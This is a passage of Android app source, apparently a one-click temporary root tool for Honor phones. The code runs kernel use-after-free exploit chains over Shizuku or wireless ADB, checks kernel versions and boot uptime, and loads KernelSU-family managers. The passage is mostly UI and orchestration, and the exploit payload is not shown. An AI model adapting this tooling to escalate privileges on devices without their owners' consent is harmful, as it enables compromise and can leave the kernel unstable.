                    "Choose a mode and connect the channel");
            pill = tr("待连接", "Waiting");
            pillColor = C_WARN;
            progress = 6;
        } else {
            int cut = t.indexOf('，');
            if (cut < 0) cut = t.indexOf(',');
            if (cut < 0) cut = t.indexOf('：');
            if (cut > 0 && cut < t.length() - 1) {
                title = t.substring(0, cut).trim();
                subtitle = t.substring(cut + 1).trim();
            }
            if (t.contains("未授权")) {
                pill = tr("待授权", "Authorize");
                pillColor = C_WARN;
                progress = 35;
            } else if (color == C_RED) {
                pill = tr("失败", "Failed");
                pillColor = C_RED;
                progress = 100;
            } else if (color == C_ACCENT) {
                pill = t.toLowerCase().contains("root")
                        ? tr("已提权", "Rooted") : tr("已就绪", "Ready");
                pillColor = C_ACCENT;
                progress = 100;
            } else if (t.contains("未连接") || t.contains("未运行")
                    || t.contains("等待") || t.contains("未发现")) {
                pill = tr("待连接", "Waiting");
                pillColor = C_WARN;
                progress = 8;
            } else {
                pill = tr("进行中", "Running");
                pillColor = C_WARN;
                progress = 45;
            }
        }
        setStatusCard(title, subtitle, pill, pillColor, progress);
    }

    private void append(final String s) {
        ui.post(new Runnable() {
            public void run() {
                buf.append(s);
                log.setText(buf.toString());
                if (execLog != null) {
                    execLog.setText(buf.toString());
                    scrollExecToBottom();
                }
            }
        });
    }

    private void scrollExecToBottom() {
        if (execScroll == null) return;
        execScroll.post(new Runnable() {
            public void run() {
                if (execScroll != null) execScroll.fullScroll(View.FOCUS_DOWN);
            }
        });
    }

    private String[] execStepLabels() {
        return new String[]{
                tr("检查设备", "Check device"),
                tr("准备载荷", "Prepare payload"),
                tr("执行漏洞", "Run exploit"),
                tr("初始化管理器", "Initialize manager"),
                tr("验证 root", "Verify root")
        };
    }

    private void setExecStage(final int index) {
        if (Looper.myLooper() != Looper.getMainLooper()) {
            ui.post(new Runnable() {
                public void run() { setExecStage(index); }
            });
            return;
        }
        execStepIndex = index;
        if (channelStatus != null
                && channelStatus.getText().toString().contains("正在提权")) {
            setStatusProgress(55 + Math.min(index, 5) * 8, C_WARN);
        }
        if (execStepViews.isEmpty()) return;
        for (int i = 0; i < execStepViews.size(); i++) {
            TextView step = execStepViews.get(i);
            String label = step.getTag() == null ? "" : String.valueOf(step.getTag());
            if (i < index) {
                step.setText("✓ " + label);
                step.setTextColor(C_ACCENT);
            } else if (i == index) {
                step.setText("● " + label);
                step.setTextColor(C_WARN);
            } else {
                step.setText("○ " + label);
                step.setTextColor(C_MUTED);
            }
        }
    }

    private void completeExecSteps() {
        setExecStage(execStepViews.size());
    }

    private void failExecStage() {
        if (Looper.myLooper() != Looper.getMainLooper()) {
            ui.post(new Runnable() {
                public void run() { failExecStage(); }
            });
            return;
        }
        if (execStepViews.isEmpty()) return;
        int failed = Math.max(0, Math.min(execStepIndex, execStepViews.size() - 1));
        for (int i = 0; i < execStepViews.size(); i++) {
            TextView step = execStepViews.get(i);
            String label = step.getTag() == null ? "" : String.valueOf(step.getTag());
            if (i < failed) {
                step.setText("✓ " + label);
                step.setTextColor(C_ACCENT);
            } else if (i == failed) {
                step.setText("✗ " + label);
                step.setTextColor(C_RED);
            } else {
                step.setText("○ " + label);
                step.setTextColor(C_MUTED);
            }
        }
    }

    private LinearLayout makeLogToolbar(final boolean inExec) {
        LinearLayout bar = new LinearLayout(this);
        bar.setOrientation(LinearLayout.HORIZONTAL);
        bar.setGravity(Gravity.CENTER_VERTICAL);
        Button copy = makeButton(tr("复制", "Copy"), C_BTN, C_TEXT);
        Button expand = makeButton(tr("展开", "Expand"), C_BTN, C_TEXT);
        Button clear = makeButton(tr("清除", "Clear"), C_BTN, C_TEXT);
        Button[] buttons = {copy, expand, clear};
        for (int i = 0; i < buttons.length; i++) {
            Button b = buttons[i];
            b.setTextSize(11);
            b.setMinHeight(0);
            b.setMinimumHeight(0);
            b.setPadding(dp(8), dp(7), dp(8), dp(7));
            LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(0,
                    LinearLayout.LayoutParams.WRAP_CONTENT, 1f);
            if (i > 0) lp.leftMargin = dp(6);
            bar.addView(b, lp);
        }
        if (inExec) execExpandBtn = expand;
        copy.setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) { copyLogToClipboard(); }
        });
        clear.setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) { clearLogBuffer(); }
        });
        expand.setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) {
                if (inExec) toggleExecExpanded();
                else showFullLogDialog();
            }
        });
        return bar;
    }

    private void copyLogToClipboard() {
        try {
            ClipboardManager cm = (ClipboardManager) getSystemService(Context.CLIPBOARD_SERVICE);
            if (cm == null) return;
            cm.setPrimaryClip(ClipData.newPlainText("HonorTempRoot",
                    buf == null ? "" : buf.toString()));
            Toast.makeText(this, tr("日志已复制", "Log copied"), Toast.LENGTH_SHORT).show();
        } catch (Throwable ignored) {}
    }

    private void clearLogBuffer() {
        ui.post(new Runnable() {
            public void run() {
                buf.setLength(0);
                if (log != null) log.setText("");
                if (execLog != null) execLog.setText("");
            }
        });
    }

    private void showFullLogDialog() {
        final Dialog[] holder = new Dialog[1];
        LinearLayout content = new LinearLayout(this);
        content.setOrientation(LinearLayout.VERTICAL);
        int p = dp(16);
        content.setPadding(p, dp(4), p, dp(8));
        TextView tv = new TextView(this);
        tv.setText(buf.toString());
        tv.setTextColor(C_TEXT);
        tv.setTextSize(10);
        tv.setTypeface(Typeface.MONOSPACE);
        tv.setLineSpacing(0f, 1.15f);
        content.addView(tv);
        showCardDialog("LOG", tr("运行日志", "Run log"), "", content, "",
                tr("关闭", "Close"), holder, null, 0.8f);
    }

    private void toggleExecExpanded() {
        if (execCard == null) return;
        execExpanded = !execExpanded;
        ViewGroup.LayoutParams lp = execCard.getLayoutParams();
        if (lp != null) {
            lp.height = (int) (getResources().getDisplayMetrics().heightPixels
                    * (execExpanded ? 0.93f : 0.80f));
            execCard.setLayoutParams(lp);
        }
        if (execExpandBtn != null) {
            execExpandBtn.setText(execExpanded ? tr("收起", "Collapse") : tr("展开", "Expand"));
        }
    }

    private void showExecDialog() {
        if (execDialog != null) return;
        try {
            execExpanded = false;
            execExpandBtn = null;
            execStepViews.clear();
            Dialog dialog = new Dialog(this);
            dialog.requestWindowFeature(Window.FEATURE_NO_TITLE);
            dialog.setCancelable(false);
            dialog.setCanceledOnTouchOutside(false);

            FrameLayout overlay = new FrameLayout(this);
            overlay.setBackgroundColor(Color.parseColor("#B8000000"));

            LinearLayout card = new LinearLayout(this);
            card.setOrientation(LinearLayout.VERTICAL);
            card.setBackground(cardBackground());
            int p = dp(18);
            card.setPadding(p, p, p, p);

            int screenH = getResources().getDisplayMetrics().heightPixels;
            FrameLayout.LayoutParams clp = new FrameLayout.LayoutParams(
                    FrameLayout.LayoutParams.MATCH_PARENT,
                    (int) (screenH * 0.80f),
                    Gravity.CENTER);
            clp.leftMargin = dp(20);
            clp.rightMargin = dp(20);
            overlay.addView(card, clp);

            LinearLayout header = new LinearLayout(this);
            header.setOrientation(LinearLayout.HORIZONTAL);
            header.setGravity(Gravity.CENTER_VERTICAL);
            View dot = new View(this);
            dot.setBackground(dotIndicator(C_ACCENT));
            LinearLayout.LayoutParams dlp = new LinearLayout.LayoutParams(dp(7), dp(7));
            dlp.rightMargin = dp(10);
            header.addView(dot, dlp);

            TextView title = new TextView(this);
            title.setText("提权执行");
            title.setTextColor(C_TEXT);
            title.setTextSize(15);
            title.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
            LinearLayout.LayoutParams tlp = new LinearLayout.LayoutParams(0,
                    LinearLayout.LayoutParams.WRAP_CONTENT, 1f);
            header.addView(title, tlp);

            TextView state = new TextView(this);
            state.setText("运行中");
            state.setTextColor(C_ACCENT);
            state.setTextSize(11);
            state.setTypeface(Typeface.MONOSPACE);
            header.addView(state);
            card.addView(header);

            View divider = new View(this);
            divider.setBackgroundColor(C_STROKE);
            LinearLayout.LayoutParams divlp = new LinearLayout.LayoutParams(
                    LinearLayout.LayoutParams.MATCH_PARENT, dp(1));
            divlp.topMargin = dp(12);
            divlp.bottomMargin = dp(10);
            card.addView(divider, divlp);

            TextView stepsTitle = new TextView(this);
            stepsTitle.setText(tr("系统状态", "System status"));
            stepsTitle.setTextColor(C_MUTED);
            stepsTitle.setTextSize(10);
            stepsTitle.setLetterSpacing(0.1f);
            stepsTitle.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
            stepsTitle.setPadding(0, 0, 0, dp(6));
            card.addView(stepsTitle);

            LinearLayout steps = new LinearLayout(this);
            steps.setOrientation(LinearLayout.VERTICAL);
            String[] labels = execStepLabels();
            for (int i = 0; i < labels.length; i++) {
                TextView step = new TextView(this);
                step.setTag(labels[i]);
                step.setText("○ " + labels[i]);
                step.setTextColor(C_MUTED);
                step.setTextSize(12);
                step.setPadding(0, dp(3), 0, dp(3));
                execStepViews.add(step);
                steps.addView(step);
            }
            card.addView(steps);

            LinearLayout execToolbar = makeLogToolbar(true);
            LinearLayout.LayoutParams execToolbarLp = new LinearLayout.LayoutParams(
                    LinearLayout.LayoutParams.MATCH_PARENT,
                    LinearLayout.LayoutParams.WRAP_CONTENT);
            execToolbarLp.topMargin = dp(8);
            execToolbarLp.bottomMargin = dp(6);
            card.addView(execToolbar, execToolbarLp);

            ScrollView sc = new ScrollView(this);
            sc.setVerticalScrollBarEnabled(false);
            TextView term = new TextView(this);
            term.setText(buf.toString());
            term.setTextColor(C_TEXT);
            term.setTextSize(11);
            term.setTypeface(Typeface.MONOSPACE);
            term.setLineSpacing(0f, 1.16f);
            term.setPadding(dp(2), dp(2), dp(2), dp(2));
            sc.addView(term);
            LinearLayout.LayoutParams logLp = new LinearLayout.LayoutParams(
                    LinearLayout.LayoutParams.MATCH_PARENT, 0, 1f);
            card.addView(sc, logLp);

            TextView hint = new TextView(this);
            hint.setText("请保持亮屏，不要触摸屏幕或切换应用");
            hint.setTextColor(C_MUTED);
            hint.setTextSize(10);
            hint.setPadding(0, dp(10), 0, 0);
            card.addView(hint);

            dialog.setContentView(overlay);
            execDialog = dialog;
            execOverlay = overlay;
            execCard = card;
            execScroll = sc;
            execLog = term;
            execTitle = title;
            execStatus = state;
            dialog.show();
            setExecStage(2);

            Window w = dialog.getWindow();
            if (w != null) {
                w.setBackgroundDrawable(new ColorDrawable(Color.TRANSPARENT));
                w.setLayout(WindowManager.LayoutParams.MATCH_PARENT,
                        WindowManager.LayoutParams.MATCH_PARENT);
                w.clearFlags(WindowManager.LayoutParams.FLAG_DIM_BEHIND);
                // exp125 can run for several minutes; HOneClick keeps the screen on for
                // the whole attempt and so do we.
                w.addFlags(WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON);
            }
            scrollExecToBottom();
        } catch (Throwable t) {
            cleanupExecDialog();
            append("[-] 执行弹窗显示失败: " + t + "\n");
        }
    }

    private void finishExecSuccess() {
        showRootSuccessHero();
        completeExecSteps();
        if (execStatus != null) {
            execStatus.setText("成功");
            execStatus.setTextColor(C_ACCENT);
        }
        if (execTitle != null) execTitle.setText("执行完成");
        scrollExecToBottom();
        ui.postDelayed(new Runnable() {
            public void run() {
                slideExecDialogDown();
            }
        }, 750L);
    }

    private void finishExecFailure() {
        failExecStage();
        if (execStatus != null) {
            execStatus.setText("失败");
            execStatus.setTextColor(C_RED);
        }
        if (execTitle != null) execTitle.setText("提权失败");
        scrollExecToBottom();
        ui.postDelayed(new Runnable() {
            public void run() {
                fadeExecDialogOut(true);
            }
        }, 500L);
    }

    private void slideExecDialogDown() {
        if (execDialog == null) return;
        final Dialog dialog = execDialog;
        final View card = execCard;
        final View overlay = execOverlay;
        if (card == null || overlay == null) {
            closeExecDialogAfterAnimation(true, false);
            return;
        }
        float distance = getResources().getDisplayMetrics().heightPixels + dp(80);
        card.animate()
                .translationY(distance)
                .alpha(0f)
                .setDuration(560)
                .setInterpolator(new AccelerateInterpolator(1.5f))
                .start();
        overlay.animate().alpha(0f).setDuration(460).start();
        ui.postDelayed(new Runnable() {
            public void run() {
                closeExecDialogAfterAnimation(true, false);
            }
        }, 580L);
    }

    private void fadeExecDialogOut(final boolean showFailure) {
        if (execDialog == null) {
            if (showFailure) showFailureDialog();
            return;
        }
        if (execOverlay != null) {
            execOverlay.animate().alpha(0f).setDuration(220).start();
        }
        ui.postDelayed(new Runnable() {
            public void run() {
                closeExecDialogAfterAnimation(false, showFailure);
            }
        }, 240L);
    }

    private void closeExecDialogAfterAnimation(boolean success, boolean showFailure) {
        Dialog d = execDialog;
        if (d != null) {
            try { d.dismiss(); } catch (Throwable ignored) {}
        }
        cleanupExecDialog();
        if (success) {
            // The main-UI styled result card is shown by the caller after the
            // execution log closes; avoid a system Toast as a second style.
        } else if (showFailure) {
            showFailureDialog();
        }
    }

    private void cleanupExecDialog() {
        execDialog = null;
        execOverlay = null;
        execCard = null;
        execScroll = null;
        execLog = null;
        execTitle = null;
        execStatus = null;
        execStepViews.clear();
        execExpandBtn = null;
        execExpanded = false;
    }

    private void showFailureDialog() {
        final Dialog[] holder = new Dialog[1];
        LinearLayout content = new LinearLayout(this);
        content.setOrientation(LinearLayout.VERTICAL);
        int p = dp(16);
        content.setPadding(p, dp(4), p, dp(8));
        addCallout(content, tr(
                "本次提权没有成功。", "Root did not succeed."), C_WARN);
        addNote(content, tr(
                "常见原因：\n\n"
                        + "1. 本次开机已经执行过一次（一次开机只能尝试一次）\n"
                        + "2. 当前开机留下过 PARKED 标记\n"
                        + "3. 开机时间太短或内存喷溅未命中",
                "Common reasons:\n\n"
                        + "1. This boot already used its single attempt\n"
                        + "2. A PARKED marker exists from an earlier attempt\n"
                        + "3. Uptime was too short or the memory spray missed"));
        addCallout(content, tr(
                "注意：失败的 UAF 可能留下内核异常状态，之后可能出现"
                        + "相机黑屏/闪退、输入异常等情况。不要继续尝试，"
                        + "请立即重启手机；重启后等待至少 5 分钟，"
                        + "再重新连接 Shizuku 或无线调试后重试。",
                "Warning: a failed UAF can leave unstable kernel state and "
                        + "may cause camera black screens/crashes or input problems. "
                        + "Do not retry in this boot. Reboot now, wait at least "
                        + "5 minutes after boot, then reconnect Shizuku or wireless "
                        + "debugging and try again."), C_WARN);
        Button reboot = makeButton(tr("立即重启", "Reboot now"), C_BTN, C_TEXT);
        reboot.setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) {
                if (holder[0] != null) {
                    try { holder[0].dismiss(); } catch (Throwable ignored) {}
                }
                executePowerAction("svc power reboot", tr("重启", "Reboot"));
            }
        });
        content.addView(reboot, dialogButtonParams());
        Button save = makeButton(tr("保存日志", "Save logs"), C_BTN, C_TEXT);
        save.setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) {
                if (holder[0] != null) {
                    try { holder[0].dismiss(); } catch (Throwable ignored) {}
                }
                saveLogFile(logLocation());
            }
        });
        content.addView(save, dialogButtonParams());
        showCardDialog("ROOT", tr("提权失败", "Root failed"), "", content,
                "", tr("稍后", "Later"), holder, null, 0.68f);
    }

    private static String firstLine(String s) {
        if (s == null) return "";
        for (String raw : s.split("\n")) {
            String line = raw.trim();
            if (line.isEmpty() || line.startsWith("__EXIT__")) continue;
            return line;
        }
        return "";
    }

    private void refreshShizukuPermissionStatus() {
        if (Shell.getMode() != Shell.MODE_SHIZUKU) return;
        if (!Shz.pingOK()) {
            setStatus("状态：Shizuku 未运行，请先启动 Shizuku", "#D88F8F");
        } else if (!Shz.permGranted()) {
            setStatus("状态：已连上 Shizuku，但未授权，请点「请求授权」", "#D8B36C");
        } else {
            setReadyStatus();
            probeRootState();
        }
    }

    private void check() {
        append("\n--- 检查 Shizuku ---\n");
        String st = Shz.status();
        append(st);
        if (st.contains("pingBinder = false")) {
            setStatus("状态：Shizuku 未运行，请先启动 Shizuku", "#D88F8F");
        } else if (st.contains("permission = DENIED")) {
            setStatus("状态：已连上 Shizuku，但未授权，请点「请求授权」", "#D8B36C");
        } else if (st.contains("permission = GRANTED")) {
            setReadyStatus();
            String up = firstLine(Shell.exec("cut -d. -f1 /proc/uptime 2>/dev/null"));
            append("[*] 开机时长: " + up + " 秒\n");
            probeRootState();
        }
    }

    private void setReadyStatus() {
        if (preferredChainForKernel(targetKernelRelease) == null) {
            setStatus(kernelVersionForRelease(targetKernelRelease) + " "
                    + tr("未内置载荷，无法提权",
                    "has no bundled payload; cannot root"), "#D88F8F");
        } else if (!targetKernelRelease.equals(currentKernel())) {
            setStatus(tr("所选内核与当前设备不一致", "Selected kernel does not match this device"),
                    "#D88F8F");
        } else {
            setStatus("状态：Shizuku 已就绪，可以开始提权", "#A8D5BA");
        }
    }

    private void reqPerm() {
        if (!Shz.pingOK()) {
            setStatus("状态：Shizuku 未运行，请先启动 Shizuku", "#D88F8F");
            return;
        }
        if (Shz.permGranted()) {
            setReadyStatus();
            probeRootState();
            return;
        }
        append("\n[*] 请求授权，请在 Shizuku 弹窗点「允许」\n");
        setStatus("状态：等待 Shizuku 授权弹窗…", "#D8B36C");
        Shz.requestPermission(REQ);
    }

    private void run() {
        String preferred = preferredChainForKernel(targetKernelRelease);
        if (preferred == null) {
            setStatus("状态：所选内核未内置载荷", "#D88F8F");
            showDialog("所选内核未内置载荷",
                    "所选目标：" + targetModelName + " / "
                            + kernelVersionForRelease(targetKernelRelease)
                            + "\n目标内核：\n" + targetKernelRelease
                            + "\n\n当前版本还没有内置该内核的提权载荷。"
                            + "请先切换到当前内核，或等待适配载荷接入。");
            return;
        }
        if (!targetKernelRelease.equals(currentKernel())) {
            setStatus("状态：所选内核与当前设备内核不一致", "#D88F8F");
            showDialog("内核版本不一致",
                    "所选目标：" + targetModelName + " / "
                            + kernelVersionForRelease(targetKernelRelease)
                            + "\n所选内核：\n" + targetKernelRelease
                            + "\n\n当前设备内核：\n" + currentKernel()
                            + "\n\n提权必须使用当前设备实际运行的内核版本，"
                            + "请在“选择机型”里选择当前内核。");
            return;
        }
        if (Shell.isUsb()) {
            copyUsbCommand(false);
            return;
        }
        if (Shell.isAdb() && !LocalAdb.isConnected() && Shz.ready()) {
            Shell.setMode(Shell.MODE_SHIZUKU);
            getSharedPreferences("temp_root", Context.MODE_PRIVATE).edit()
                    .putInt("channel", Shell.MODE_SHIZUKU).apply();
            refreshChannelRows();
            append("[*] 无线调试未连接，改用 Shizuku 通道\n");
            setStatus("状态：无线调试未连接，已改用 Shizuku 通道", "#A8D5BA");
        }
        if (!Shell.ready()) {
            setStatus(Shell.isAdb()
                    ? "状态：无线调试未连接，请先配对并连接"
                    : "状态：Shizuku 未就绪，请先连接并授权", "#D88F8F");
            return;
        }
        if (!supportsKernel(selectedChain, targetKernelRelease)) {
            selectedChain = preferred;
            getSharedPreferences("temp_root", Context.MODE_PRIVATE).edit()
                    .putString("chain", selectedChain).apply();
            refreshChainRows();
            append("[*] " + tr("已按所选内核切换漏洞链", "Switched chain for selected kernel")
                    + ": " + preferred + "\n");
        }
        if (!supportsKernel(selectedChain, targetKernelRelease)) {
            String supported = supportedKernelVersionsForChain(selectedChain);
            setStatus("状态：当前内核未匹配内置载荷", "#D88F8F");
            showDialog("当前内核未适配",
                    "当前漏洞链只支持以下内核：\n\n" + supported
                    + "\n\n所选内核：\n" + targetKernelRelease
                    + "\n\n新内核可先用「适配手机」生成本机 profile / ko-syms"
                    + "（支持 5.15 / 6.1 / 6.6 / 6.12 / 6.18 内核），生成后 99491 链会自动使用。");
            return;
        }
        if ((CHAIN_98260.equals(selectedChain) || CHAIN_53361.equals(selectedChain)
                || CHAIN_43499.equals(selectedChain))
                && !isKernelSuReady()) {
            String chainName = CHAIN_98260.equals(selectedChain)
                    ? "CVE-2026-98260"
                    : CHAIN_43499.equals(selectedChain)
                    ? "CVE-2026-43499" : "CVE-2026-53361";
            setStatus("状态：" + chainName + " 备用链需要 KernelSU 官方管理器", "#D88F8F");
            showDialog("备用链需要 KernelSU",
                    chainName + " 当前只支持 KernelSU 官方管理器。\n\n"
                    + "请先在「临时 root 管理工具」里选择 KernelSU；"
                    + "KernelSU Next、SukiSU Ultra、SukiSU Nova 暂不支持此备用链。");
            return;
        }
        doRun();
    }

    private boolean isKernelSuReady() {
        return selectedManager >= 0
                && selectedManager < managers.size()
                && managers.get(selectedManager).installed
                && KERNELSU_PKG.equals(managers.get(selectedManager).pkg);
    }

    private boolean waitForUptime(final long uptimeSec, final long remainingSec)
            throws InterruptedException {
        final CountDownLatch latch = new CountDownLatch(1);
        final boolean[] proceed = {false};
        ui.post(new Runnable() {
            public void run() {
                try {
                    final boolean[] done = {false};
                    final long end = SystemClock.elapsedRealtime()
                            + remainingSec * 1000L;
                    final Dialog[] holder = new Dialog[1];
                    LinearLayout content = new LinearLayout(MainActivity.this);
                    content.setOrientation(LinearLayout.VERTICAL);
                    int p = dp(16);
                    content.setPadding(p, dp(4), p, dp(8));
                    final TextView status = new TextView(MainActivity.this);
                    status.setTextColor(C_TEXT);
                    status.setTextSize(13);
                    status.setLineSpacing(0f, 1.2f);
                    status.setPadding(dp(14), dp(12), dp(14), dp(12));
                    status.setBackground(rounded(C_ROW, C_STROKE, 14));
                    status.setText(countdownMessage(uptimeSec, remainingSec));
                    content.addView(status);
                    if (isHonor90Gt143204Kernel()) {
                        addCallout(content, tr(
                                "荣耀 90 GT 最佳提权时间：开机后 5～10 分钟；到 5 分钟后这个时间最合适。",
                                "Honor 90 GT best rooting window: 5–10 minutes after boot; "
                                        + "once 5 minutes have passed, this is the ideal time."),
                                C_MUTED);
                    }
                    addCallout(content, tr(
                            "倒计时结束后会自动开始提权；也可以点「取消」停止。",
                            "Rooting starts automatically when the countdown ends; "
                                    + "tap Cancel to stop."), C_MUTED);
                    showCardDialog("ROOT",
                            tr("开机时间不足 5 分钟", "Uptime under 5 minutes"),
                            "", content, "", tr("取消", "Cancel"), holder,
                            new Runnable() {
                                public void run() {
                                    proceed[0] = false;
                                    latch.countDown();
                                }
                            }, 0.58f);
                    final Dialog dialog = holder[0];
                    if (dialog != null && dialog.getWindow() != null) {
                        dialog.getWindow().addFlags(
                                WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON);
                    }
                    if (dialog == null) {
                        proceed[0] = false;
                        latch.countDown();
                        return;
                    }
                    dialog.setOnDismissListener(new DialogInterface.OnDismissListener() {
                        public void onDismiss(DialogInterface d) {
                            done[0] = true;
                            latch.countDown();
                        }
                    });
                    final Runnable tick = new Runnable() {
                        public void run() {
                            if (done[0]) return;
                            long msLeft = end - SystemClock.elapsedRealtime();
                            if (msLeft <= 0) {
                                proceed[0] = true;
                                if (holder[0] != null) holder[0].dismiss();
                                return;
                            }
                            long leftSec = (msLeft + 999) / 1000;
                            long elapsed = remainingSec - leftSec;
                            if (elapsed < 0) elapsed = 0;
                            status.setText(countdownMessage(uptimeSec + elapsed, leftSec));
                            ui.postDelayed(this, 500);
                        }
                    };
                    ui.post(tick);
                } catch (Throwable t) {
                    proceed[0] = false;
                    latch.countDown();
                }
            }
        });
        latch.await();
        return proceed[0];
    }

    private static String countdownMessage(long uptimeSec, long remainingSec) {
        return "已开机 " + formatDuration(uptimeSec) + "，不足 5 分钟。\n\n"
                + "还需等待 " + formatDuration(remainingSec)
                + "，倒计时结束后会自动开始提权。\n\n"
                + "也可以点「取消」停止。";
    }

    private static String formatDuration(long sec) {
        if (sec < 0) sec = 0;
        long m = sec / 60;
        long s = sec % 60;
        if (m >= 60) {
            return (m / 60) + " 小时 " + (m % 60) + " 分";
        }
        if (m > 0) return m + " 分 " + s + " 秒";
        return s + " 秒";
    }

    private boolean maybeWarnLongUptime() {
        if (successHero != null && successHero.getVisibility() == View.VISIBLE) {
            return false;
        }
        final long up = SystemClock.elapsedRealtime() / 1000;
        if (up <= MAX_ROOT_UPTIME_SEC) return false;
        final Dialog[] holder = new Dialog[1];
        LinearLayout content = new LinearLayout(this);
        content.setOrientation(LinearLayout.VERTICAL);
        int p = dp(16);
        content.setPadding(p, dp(4), p, dp(8));
        addCallout(content, tr(
                "本次开机已经运行 " + formatDuration(up) + "，超过 15 分钟。\n\n"
                        + "开机 15 分钟后内核内存状态更复杂，一次性 UAF 的成功率会下降；"
                        + "失败还可能留下内核异常，导致相机黑屏/闪退等问题。\n\n"
                        + "必须先重启手机。重启后等待至少 5 分钟，"
                        + "并建议在开机 15 分钟内完成提权。"
                        + (isHonor90Gt143204Kernel()
                                ? "\n\n荣耀 90 GT 最佳窗口是开机后 5～10 分钟，这个时间最合适。"
                                : ""),
                "This boot has been running for " + formatDuration(up)
                        + ", over 15 minutes.\n\n"
                        + "After 15 minutes the kernel heap state is more complex, "
                        + "the one-shot UAF success rate drops, and a failed attempt may "
                        + "leave unstable kernel state and cause camera black screens/crashes.\n\n"
                        + "Reboot first. Wait at least 5 minutes after boot and root within "
                        + "the first 15 minutes."), C_WARN);
        addCardButtonPair(content, holder, tr("取消", "Cancel"), null,
                tr("立即重启", "Reboot now"), new Runnable() {
                    public void run() {
                        executePowerAction("svc power reboot", tr("重启", "Reboot"));
                    }
                });
        showCardDialog("UPTIME", tr("需要先重启", "Reboot required"),
                tr("本次开机已经运行 ", "This boot has been running for ")
                        + formatDuration(up), content, "", null, holder, null, 0.58f);
        return true;
    }

    /**
     * Runs a long shell command (the exploit) and appends a progress line to
     * the in-app log every 30 seconds, so the UI does not look frozen while
     * the one-shot exploit takes several minutes.
     */
    private String execWithProgress(String cmd) {
        final java.util.concurrent.atomic.AtomicBoolean running =
                new java.util.concurrent.atomic.AtomicBoolean(true);
        final long startMs = System.currentTimeMillis();
        Thread ticker = new Thread(new Runnable() {
            public void run() {
                while (running.get()) {
                    try {
                        Thread.sleep(30000L);
                    } catch (InterruptedException e) {
                        return;
                    }
                    if (!running.get()) return;
                    long sec = (System.currentTimeMillis() - startMs) / 1000L;
                    append("[*] 提权执行中… 已等待 " + sec + " 秒（漏洞链通常需要数分钟）\n");
                    final long secFinal = sec;
                    ui.post(new Runnable() {
                        public void run() {
                            setStatusCard(tr("正在提权", "Rooting"),
                                    tr("已等待 " + secFinal + " 秒，请勿退出并保持无线调试连接",
                                            "Waited " + secFinal + "s; do not leave and keep wireless debugging connected"),
                                    tr("进行中", "Running"), C_WARN, 55);
                        }
                    });
                }
            }
        });
        ticker.setDaemon(true);
        ticker.start();
        try {
            // A dead link must not freeze the run forever: cap the exploit at
            // 15 minutes (HOneClick 125 takes about 6).
            return Shell.exec(cmd, 15L * 60L * 1000L);
        } finally {
            running.set(false);
            ticker.interrupt();
        }
    }

    private void doRun() {
        if (honeyLabelForKernel(currentKernel()) != null
                && CHAIN_99491.equals(selectedChain)) {
            int honeyManager = -1;
            for (int i = 0; i < managers.size(); i++) {
                if (managers.get(i).installed
                        && SUKISU_NOVA_PKG.equals(managers.get(i).pkg)) {
                    honeyManager = i;
                    break;
                }
            }
            if (honeyManager < 0) {
                setStatus("状态：125 内核需要 SukiSU Nova 管理器", "#D88F8F");
                showDialog("需要 SukiSU Nova",
                        "当前 6.12.81-g890797 内核使用 HOneClick 的 99491/125 载荷，"
                                + "该 LKM 绑定 SukiSU Nova 管理器（com.sukisu.nova）。\n\n"
                                + "请先安装 SukiSU Nova，"
                                + "或确认 com.sukisu.nova 仍然安装后重新打开本 APP。");
                return;
            }
            if (selectedManager != honeyManager) {
                selectedManager = honeyManager;
                getSharedPreferences("temp_root", Context.MODE_PRIVATE).edit()
                        .putString("manager", SUKISU_NOVA_PKG).apply();
                refreshManagerRows();
                append("[*] 当前内核使用 HOneClick 125 的 SukiSU Nova 载荷，"
                        + "已自动切换管理器\n");
            }
        }
        if (managers.isEmpty() || selectedManager < 0 || selectedManager >= managers.size()
                || !managers.get(selectedManager).installed) {
            setStatus("状态：未检测到已安装的 root 管理器", "#D88F8F");
            showDialog("未检测到管理器",
                    "需要先安装 KernelSU / KernelSU Next / SukiSU 等 KernelSU 系管理器之一，然后重新打开本 APP。");
            return;
        }
        if (maybeWarnLongUptime()) return;
        final ManagerInfo chosen = managers.get(selectedManager);
        runBtn.setEnabled(false);
        getWindow().addFlags(WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON);
        // Do not show "正在提权" before the uptime check: on 90 GT the
        // 5-minute countdown may still be running. The real "正在提权"
        // status is set only after the wait/check passes.
        setStatus("状态：正在检查提权条件…", "#D8B36C");
        new Thread(new Runnable() {
            public void run() {
                boolean ok = false;
                boolean already = false;
                boolean handled = false;
                boolean attempted = false;
                final boolean[] generatedUsed = {false};
                try {
                    append("\n=== 开始 ===\n");
                    // 3) Check boot uptime. If below 5 minutes, show a live
                    //    countdown and continue automatically once it elapses.
                    String upStr = firstLine(Shell.execLocal("cut -d. -f1 /proc/uptime 2>/dev/null", 10000L));
                    long up = -1;
                    try { up = Long.parseLong(upStr); } catch (Throwable ignored) {}
                    if (up >= 0) {
                        append("[*] 已开机 " + formatDuration(up) + "（" + up + " 秒）\n");
                    } else {
                        append("[*] 未读取到开机时间，直接继续\n");
                    }
                    if (up >= 0 && up < MIN_UPTIME_SEC) {
                        long remain = MIN_UPTIME_SEC - up;
                        append("[*] 开机时间不足 5 分钟，倒计时 "
                                + formatDuration(remain) + " 后自动开始…\n");
                        setStatus("状态：开机时间不足 5 分钟，等待倒计时", "#D8B36C");
                        ui.post(new Runnable() {
                            public void run() {
                                Toast.makeText(MainActivity.this,
                                        "开机不足 5 分钟，正在等待倒计时，请保持屏幕开启",
                                        Toast.LENGTH_LONG).show();
                            }
                        });
                        boolean cont = waitForUptime(up, remain);
                        if (!cont) {
                            append("[*] 已取消等待\n");
                            setStatus("状态：已取消提权", "#D8B36C");
                            handled = true;
                            return;
                        }
                        if (isHonor90Gt143204Kernel()) {
                            append("[*] 这个时间最合适。\n");
                            setStatus("状态：已开机约 5 分钟，这个时间最合适。继续提权…",
                                    "#D8B36C");
                        } else {
